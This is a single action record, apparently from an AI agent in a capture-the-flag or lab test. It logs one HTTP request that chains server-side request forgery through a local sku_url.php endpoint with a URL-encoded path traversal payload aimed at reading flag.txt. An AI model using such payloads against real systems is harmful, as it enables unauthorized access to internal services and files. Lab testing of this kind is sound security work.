# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试URL编码路径遍历payload绕过解析

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API对编码路径遍历的响应差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_validation?sku=%2e%2e%2fflag.txt","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"测试URL编码路径遍历payload绕过解析","identifier":"ssrf_validation_path_traversal_encoded","next_movements":[{"id":"ssrf_validation_path_traversal","op":"done"}]}
```

